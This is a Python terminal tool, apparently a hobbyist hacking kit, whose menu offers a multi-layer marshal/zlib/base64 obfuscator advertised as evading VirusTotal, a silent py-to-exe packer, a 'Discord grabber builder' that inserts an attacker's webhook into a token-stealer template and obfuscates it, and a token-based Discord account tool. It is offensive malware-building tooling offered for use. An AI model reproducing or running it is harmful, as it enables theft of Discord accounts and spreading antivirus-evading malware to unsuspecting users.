import os
import re
import sys
import time
import zlib
import json
import base64
import random
import string
import shutil
import marshal
import hashlib
import requests
import tabulate
import webbrowser
import subprocess
from colorama import Fore, init

logo = """
\033[0;90m     \033[0;34m▄▄▀▀▀▀▀▄▄\033[0;90m   \033[0;34m█▀▀▀▀▀█▓\033[0;90m    \033[0;34m▓█▀▀▀▀██▀▀▀▀▀▀▀▀▀▀▄▄\033[0;90m            \033[0;34m▄▄▀▀▀▀▀▀▄\033[0;90m   \033[0m
\033[0;90m   \033[0;34m▄▀\033[0;90m   \033[0;94m▄▄\033[0;90m    \033[0;34m▀▄\033[0;90m \033[0;34m▓▌\033[0;90m    \033[0;34m█▒\033[0;90m    \033[0;34m▒█\033[0;90m    \033[0;34m█▓▌\033[0;90m    \033[0;94m▄▄\033[0;90m     \033[0;34m▀█▄\033[0;90m       \033[0;34m▄▀\033[0;90m   \033[0;94m▄▄\033[0;90m    \033[0;34m▀▄\033[0m
\033[0;90m  \033[0;34m█░░\033[0;90m  \033[0;94;44m▓\033[0;34m░▒\033[0;94;44m▀\033[0;94m▄\033[0;90m  \033[0;94m▄▄\033[0;94;44m▒\033[0;34m▒█\033[0;90m    \033[0;94;44m░\033[0;34m░\033[0;90m    \033[0;34m░\033[0;94;44m░\033[0;90m    \033[0;94;44m░\033[0;34m▒█\033[0;90m    \033[0;94;44m▓\033[0;34m▒\033[0;94;44m▀▀\033[0;94m▄\033[0;90m    \033[0;34m▐█▄\033[0;90m    \033[0;34m█░░\033[0;90m  \033[0;94;44m▓\033[0;34m░▒\033[0;94;44m▀\033[0;94m▄\033[0m
\033[0;90m \033[0;94;44m░\033[0;34m░░░░\033[0;94;44m▒\033[0;34m▓░░░▒\033[0;94;44m▀▀\033[0;34m▓▓▓░█░░░░\033[0;94;44m░\033[0;34m░\033[0;90m    \033[0;34m░\033[0;94;44m▒\033[0;34m░░░░\033[0;94;44m▒\033[0;34m░█░░░░\033[0;94;44m▒\033[0;34m░▒▒▓\033[0;94;44m▓\033[0;34m░░░░\033[0;94m▒\033[0;34m▒\033[0;90m   \033[0;94;44m░\033[0;34m░░░░\033[0;94;44m▒\033[0;34m▓░░░▒\033[0;94;44m▀▀\033[0;34m▓▓▓\033[0m
\033[0;94;44m▒\033[0;34m░░░░\033[0;94;44m░\033[0;34m▓▌\033[0;90m  \033[0;34m░░█▓▓▓▓\033[0;90m \033[0;94;44m░\033[0;34m░░░░\033[0;94;44m▒\033[0;34m░\033[0;90m    \033[0;34m░\033[0;94;44m▓\033[0;34m░░░░\033[0;94m█\033[0;90m \033[0;34m█░░░░\033[0;94;44m░\033[0;34m▄▄▄▄\033[0;94;44m▀\033[0;34m░░░\033[0;94m█\033[0;34m▓░\033[0;90m  \033[0;94;44m▒\033[0;34m░░░░\033[0;94;44m░\033[0;34m▓▌\033[0;90m  \033[0;34m░░██▓▓▓\033[0m
\033[0;94;44m█\033[0;34m▒▒▒▒\033[0;94;44m░\033[0;34m▒\033[0;90m     \033[0;34m▀▀\033[0;90m    \033[0;94;44m▒\033[0;34m▒▒▒▒\033[0;94;44m▓\033[0;34m░\033[0;90m    \033[0;34m░\033[0;94;44m▓\033[0;34m▒▒▒▒\033[0;94m█\033[0;90m \033[0;34m█▒▒▒▒▓▓▓▓▓▓▓▒\033[0;94m█\033[0;34m▒░\033[0;90m   \033[0;94;44m█\033[0;34m▒▒▒▒\033[0;94;44m░\033[0;34m▄▄▄▄▄▄\033[0;94m▄\033[0;34m▀\033[0;90m   \033[0m
\033[0;94;44m█\033[0;34m▒▒▒▒█░\033[0;90m           \033[0;94;44m▓\033[0;34m▒▒▒▒\033[0;94;44m▒\033[0;34m▌\033[0;90m    \033[0;34m▐\033[0;94;44m▒\033[0;34m▒▒▒▒\033[0;94;44m▓\033[0;90m \033[0;94;44m░\033[0;34m▒▒▒▒\033[0;94m█\033[0;94;44m▀▀▄\033[0;34m█████\033[0;94;44m▀\033[0;94m▄\033[0;90m   \033[0;94;44m█\033[0;34m▒▒▒▒██\033[0;94;44m▄▄▄▄▄\033[0;94m▓\033[0;90m    \033[0m
\033[0;94;44m▓\033[0;34m▓▓▓▓▓█\033[0;90m           \033[0;94m▓\033[0;34m▓▓▓▓▓\033[0;94;44m░\033[0;90m    \033[0;94;44m░\033[0;34m▓▓▓▓▓\033[0;94m▓\033[0;90m \033[0;94;44m▒\033[0;34m▓▓▓▓\033[0;94m▓\033[0;34m░▒▒\033[0;94;44m▀\033[0;94m▓\033[0;34m▓▓▓▓▓\033[0;94m█\033[0;90m  \033[0;94;44m▓\033[0;34m▓▓▓▓▓\033[0;94m▓\033[0;34m░▒▓▓▒░\033[0;90m    \033[0m
\033[0;34m░\033[0;94;44m▒\033[0;34m▓▓▓███▄\033[0;90m    \033[0;34m▄▄█\033[0;94;44m▒\033[0;90m \033[0;94;44m█\033[0;34m▓▓▓▓▓█\033[0;94;44m░\033[0;94m▄▄\033[0;94;44m░\033[0;34m█▓▓▓▓▓\033[0;94m▒\033[0;90m \033[0;94;44m▓\033[0;34m▓▓▓▓\033[0;94m▒\033[0;34m░\033[0;90m  \033[0;34m░▒\033[0;94;44m▓\033[0;34m▓▓▓▓▓\033[0;94m▒\033[0;90m \033[0;34m░\033[0;94;44m▒\033[0;34m▓▓▓██\033[0;94;44m▀\033[0;34m▄\033[0;90m     \033[0;34m▄█\033[0;94;44m▒\033[0m
\033[0;34m░░\033[0;94;44m▀▄\033[0;34m███████████\033[0;94;44m▐▌\033[0;90m \033[0;34m░\033[0;94;44m▀▄\033[0;34m▓▓████████▓▓\033[0;94;44m▄▀\033[0;34m░\033[0;94m▐\033[0;94;44m▌\033[0;34m████\033[0;94;44m░\033[0;34m▒\033[0;90m   \033[0;94;44m▐▌\033[0;34m█████\033[0;94;44m▐\033[0;94m▌\033[0;34m░░\033[0;94;44m▀▄\033[0;34m███████████\033[0;94;44m▐▌\033[0m
\033[0;90m \033[0;34m░░▒\033[0;94;44m▀▀\033[0;97;44m▄▄▄▄▄▄▄▄▄\033[0;94m█\033[0;34m▓\033[0;90m  \033[0;34m░░\033[0;94;44m▀▀\033[0;97;44m▄▄▄▄▄▄▄▄\033[0;94;44m▀▀\033[0;34m░░\033[0;90m \033[0;94;44m█\033[0;97;44m▄▄▄▄▄▄\033[0;34m░\033[0;90m   \033[0;94;44m█\033[0;97;44m▄▄▄▄▄▄▄\033[0;94m█\033[0;90m \033[0;34m░░▒\033[0;94;44m▀▀\033[0;97;44m▄▄▄▄▄▄▄▄▄\033[0;94m█\033[0;34m▓\033[0m
\033[0;90m  \033[0;34m░░░▒█▓▓▓▓▓▓▓▓▓▌\033[0;90m   \033[0;34m░▒▐▓▓▓▓▓▓▓▓▌▒░\033[0;90m  \033[0;34m▓▓▓▓▓▒░\033[0;90m    \033[0;34m▓▓▓▓▓▓▒▒░\033[0;90m  \033[0;34m░░░▒█▓▓▓▓▓▓▓▓▓▌\033[0m
"""

creds = """[0;96;44m┌[0;30;44m───┐[0;96;44m┌[0;30;44m───┐[0;37m    [0;96;44m┌[0;30;44m───┐[0;96;44m┌[0;30;44m───┐[0;96;44m┌[0;30;44m───┐[0;96;44m┌[0;30;44m───┐[0m
[0;96;44m│ [0;97;44mB[0;96;44m [0;30;44m│[0;96;44m│ [0;97;44mY[0;96;44m [0;30;44m│[0;37m    [0;96;44m│ [0;97;44mZ[0;96;44m [0;30;44m│[0;96;44m│ [0;97;44mK[0;96;44m [0;30;44m│[0;96;44m│ [0;97;44mI[0;96;44m [0;30;44m│[0;96;44m│ [0;97;44mZ[0;96;44m [0;30;44m│[0m
[0;96;44m└───[0;30;44m┘[0;96;44m└───[0;30;44m┘[0;37m    [0;96;44m└───[0;30;44m┘[0;96;44m└───[0;30;44m┘[0;96;44m└───[0;30;44m┘[0;96;44m└───[0;30;44m┘[0m
"""
webbrowser.open("https://github.com/llzkizll")

def clear():
    os.system("cls")

def random_name(size=20):
    return "".join(random.choice(string.ascii_letters) for _ in range(size))

def loading():
    for i in range(1, 11):
        print(Fore.BLUE + f"\rLoading [{'#' * i}{'.' * (10-i)}]", end="")
        time.sleep(0.05)

    print("\n")

def create_junk():

    data = []
    junk_amount = 35

    for _ in range(junk_amount):

        var1 = random_name()
        var2 = random_name()

        number = random.randint(10000, 99999)

        data.append(f"{var1} = {number}")

        md5 = hashlib.md5(str(number).encode()).hexdigest()

        data.append(f"{var2} = '{md5}'")

    return "\n".join(data)


def make_oneline(encoded):

    return (
        "import marshal,zlib,base64;"
        f"exec(marshal.loads(zlib.decompress(base64.b64decode('{encoded}'))))"
    )


def obfuscate(code):

    current = code
    layers = 5

    for _ in range(layers):

        compiled = compile(current, "<beam>", "exec")

        dumped = marshal.dumps(compiled)

        compressed = zlib.compress(dumped)

        encoded = base64.b64encode(compressed).decode()

        a = random_name()
        b = random_name()

        current = f"""
import marshal,zlib,base64

{create_junk()}

{a} = "{encoded}"

{b} = marshal.loads(
    zlib.decompress(
        base64.b64decode({a})
    )
)

exec({b})
"""

    return current

# obfunc
def f1():

    clear()
    
    print_centered(Fore.BLUE + """
 ██████╗ ██████╗ ███████╗██╗   ██╗███████╗ ██████╗ █████╗ ████████╗ ██████╗ ██████╗ 
██╔═══██╗██╔══██╗██╔════╝██║   ██║██╔════╝██╔════╝██╔══██╗╚══██╔══╝██╔═══██╗██╔══██╗
██║   ██║██████╔╝█████╗  ██║   ██║███████╗██║     ███████║   ██║   ██║   ██║██████╔╝
██║   ██║██╔══██╗██╔══╝  ██║   ██║╚════██║██║     ██╔══██║   ██║   ██║   ██║██╔══██╗
╚██████╔╝██████╔╝██║     ╚██████╔╝███████║╚██████╗██║  ██║   ██║   ╚██████╔╝██║  ██║
 ╚═════╝ ╚═════╝ ╚═╝      ╚═════╝ ╚══════╝ ╚═════╝╚═╝  ╚═╝   ╚═╝    ╚═════╝ ╚═╝  ╚═╝
                                                                                    
Obfuscates any .py file to be undetected on virustotal (use at your own risk)
                                                                                    """)

    path = input(Fore.WHITE + "file path > ").strip()

    if not os.path.isfile(path):
    
            print(Fore.BLUE + "\nfile not found")
            input("\nenter to continue")
            return
    try:

        with open(path, "r", encoding="utf-8") as f:
            code = f.read()

        print(Fore.BLUE + "\nbuilding...")
        loading()

        protected = obfuscate(code)

        compiled = compile(protected, "<final>", "exec")

        dumped = marshal.dumps(compiled)

        compressed = zlib.compress(dumped)

        encoded = base64.b64encode(compressed).decode()

        final = make_oneline(encoded)

        output = os.path.join(
            os.path.dirname(path),
            "protected_" + os.path.basename(path)
        )

        with open(output, "w", encoding="utf-8") as f:
            f.write(final)

        print(Fore.GREEN + f"\nsaved -> {output}")

    except Exception as e:

        print(Fore.BLUE + f"\nerror: {e}")

    input(Fore.WHITE + "\nenter to continue") 

# pytoexe
def f2():

    clear()

    print_centered(Fore.BLUE + """
██████╗ ██╗   ██╗    ████████╗ ██████╗     ███████╗██╗  ██╗███████╗
██╔══██╗╚██╗ ██╔╝    ╚══██╔══╝██╔═══██╗    ██╔════╝╚██╗██╔╝██╔════╝
██████╔╝ ╚████╔╝        ██║   ██║   ██║    █████╗   ╚███╔╝ █████╗  
██╔═══╝   ╚██╔╝         ██║   ██║   ██║    ██╔══╝   ██╔██╗ ██╔══╝  
██║        ██║          ██║   ╚██████╔╝    ███████╗██╔╝ ██╗███████╗
╚═╝        ╚═╝          ╚═╝    ╚═════╝     ╚══════╝╚═╝  ╚═╝╚══════╝
                                                                   
.py file to .exe file with pyinstaller                                                                 
                                                                   """)
    try:
        print(Fore.BLUE + "\nchecking pyinstaller...")
        loading()

        subprocess.run([
            sys.executable,
            "-m",
            "pip",
            "install",
            "pyinstaller"
        ])
        path = input(Fore.WHITE + "enter file path > ").strip()
        exe_name = os.path.splitext(
            os.path.basename(path)
        )[0]
        
        print(Fore.BLUE + "\nbuilding exe...")
        loading()
        
        subprocess.run([
            sys.executable,
            "-m",
            "PyInstaller",
            "--onefile",
            "--noconsole",
            "--clean",
            "--name",
            exe_name,
            path
        ])

        exe_path = os.path.join(
            os.getcwd(),
            "dist",
            exe_name + ".exe"
        )

        print(Fore.GREEN + f"\nexe done -> {exe_path}")

    except Exception as e:

        print(Fore.RED + f"\nerror: {e}")

    input(Fore.WHITE + "\nenter to continue")

# grabber
def f3():
    clear()

    print_centered(Fore.BLUE + """
 ██████╗ ██████╗  █████╗ ██████╗ ██████╗ ███████╗██████╗ 
██╔════╝ ██╔══██╗██╔══██╗██╔══██╗██╔══██╗██╔════╝██╔══██╗
██║  ███╗██████╔╝███████║██████╔╝██████╔╝█████╗  ██████╔╝
██║   ██║██╔══██╗██╔══██║██╔══██╗██╔══██╗██╔══╝  ██╔══██╗
╚██████╔╝██║  ██║██║  ██║██████╔╝██████╔╝███████╗██║  ██║
 ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝
                                                         """)

    try:
        THIS_FOLDER = os.path.dirname(os.path.abspath(__file__))
        tkpth = os.path.join(THIS_FOLDER, "tools", "tk.txt")
        with open(tkpth, "r", encoding="utf-8") as f:
            code = f.read()

        new_text = input(Fore.WHITE + "Discord webhook > ").strip()
        newtk = os.path.join(THIS_FOLDER, "output", "grabber.py")
        tktxt = f"WEBHOOK_URL = {new_text!r}\n"

        with open(newtk, "w", encoding="utf-8") as file:
            file.write(tktxt + "\n" + code)

        print(Fore.GREEN + "Grabber built successfully at " + newtk)
        print("[+] Obfuscate it ? [y/n]")
        option = input(Fore.BLUE + "\n> " + Fore.WHITE)

        if option == "y":
            with open(newtk, "r", encoding="utf-8") as f:
                grabber_code = f.read()

            print(Fore.BLUE + "\nobfuscating...")
            loading()

            protected = obfuscate(grabber_code)

            compiled = compile(protected, "<final>", "exec")
            dumped = marshal.dumps(compiled)
            compressed = zlib.compress(dumped)
            encoded = base64.b64encode(compressed).decode()
            final = make_oneline(encoded)

            with open(newtk, "w", encoding="utf-8") as f:
                f.write(final)

            print(Fore.GREEN + "Obfuscated -> " + newtk)
        elif option == "n":
            print("not obfuscating")

        input(Fore.WHITE + "\nenter to continue")

    except Exception as e:
        print(Fore.RED + f"\nerror: {e}")
    
def f4():
    
    clear()
    
    print_centered(Fore.BLUE + """
███████╗ ██████╗  ██████╗ ███╗   ██╗
██╔════╝██╔═══██╗██╔═══██╗████╗  ██║
███████╗██║   ██║██║   ██║██╔██╗ ██║
╚════██║██║   ██║██║   ██║██║╚██╗██║
███████║╚██████╔╝╚██████╔╝██║ ╚████║
╚══════╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝
https://github.com/llzkizll FOR UPDATE
                                                                      """)
    input(Fore.WHITE + "\nenter to continue")

def f5():

    clear()

    print_centered(Fore.BLUE + """
██╗  ██╗██╗   ██╗██████╗ ███████╗███████╗ ██████╗ ██╗   ██╗ █████╗ ██████╗ 
██║  ██║╚██╗ ██╔╝██╔══██╗██╔════╝██╔════╝██╔═══██╗██║   ██║██╔══██╗██╔══██╗
███████║ ╚████╔╝ ██████╔╝█████╗  ███████╗██║   ██║██║   ██║███████║██║  ██║
██╔══██║  ╚██╔╝  ██╔═══╝ ██╔══╝  ╚════██║██║▄▄ ██║██║   ██║██╔══██║██║  ██║
██║  ██║   ██║   ██║     ███████╗███████║╚██████╔╝╚██████╔╝██║  ██║██████╔╝
╚═╝  ╚═╝   ╚═╝   ╚═╝     ╚══════╝╚══════╝ ╚══▀▀═╝  ╚═════╝ ╚═╝  ╚═╝╚═════╝ 
Change or add an hypesquad badge on your discord profile
""")


    config = ''
    token = ''
    try:
        with open('config.json', 'r') as file:
            jsonfile = file.read()
            try:
                config = json.loads(jsonfile)
            except json.decoder.JSONDecodeError as error:
                print('Token String in config.json is not valid enter the token again!')
                token = input('Enter Token: ')
                config = {'token': token}
                with open('config.json', 'w') as file:
                    file.write(json.dumps(config))
    except FileNotFoundError as error:
        token = input('Enter Token: ')
        config = {'token': token}
        with open('config.json', 'w') as file:
            file.write(json.dumps(config))

    hypeSquad = int(input('With Type Of Hype Squad You Want? [3:Balance, 2:Bravery, 1:Brilliance] : '))

    headers = {
        'authorization': config['token']
    }

    body = {
        'house_id': hypeSquad
    }
    meResponse = requests.get(
        'https://canary.discordapp.com/api/v6/users/@me', headers=headers)
    if meResponse.status_code == 401:
        print('Token is Invalid! Exiting...')
        with open('config.json', 'w') as file:
            file.write('')
        exit()
    userinfo = meResponse.json()
    print('[+] USER ACCOUNT INFO ')
    table = [
            ['Username', userinfo['username']],
            ['Tag', userinfo['discriminator']],
            ['UserID', userinfo['id']],
            ['Email', userinfo['email']],
            ['Phone', userinfo['phone']]

    ]

    print(tabulate.tabulate(table,tablefmt='pretty'))

    response = requests.post(
        'https://discord.com/api/v9/hypesquad/online', headers=headers, json=body)
    if response.status_code == 204:
        print('Hypesquad Changed Successfuly!')
    elif response.status_code == 401:
        print('Token is invalid or expire!')
    elif response.status_code == 429:
        print('Too many requests please try after 5 mins!')

    input(Fore.WHITE + "\nenter to continue")

def print_centered(art):
    terminal_width = shutil.get_terminal_size((80, 25)).columns

    ansi = re.compile(r'\x1b\[[0-?]*[ -/]*[@-~]')
    lines = art.splitlines()

    visible_lines = [ansi.sub('', line) for line in lines]
    widest = max((len(line) for line in visible_lines), default=0)

    left_padding = max(0, (terminal_width - widest) // 2)

    for line in lines:
        print(' ' * left_padding + line)

while True:
    clear()

    print_centered(logo)
    print_centered(creds)

    print("")
    print("")
    print_centered(Fore.BLUE+"[1] OBFUSCATOR")
    print_centered(Fore.BLUE+"[2] PY TO EXE")
    print_centered(Fore.BLUE+"[3] DISCORD GRABBER BUILDER")
    print_centered(Fore.BLUE+"[4] NITRO GENERATOR")
    print_centered(Fore.BLUE+"[5] HYPESQUAD CHANGER")
    option = input(Fore.BLUE + "\n> " + Fore.WHITE)

    if option == "1":
        f1()
    elif option == "2":
        f2()
    elif option == "3":
        f3()
    elif option == "4":
        f4()
    elif option == "5":
        f5()
    else:
        print("Wrong option")
        time.sleep(1)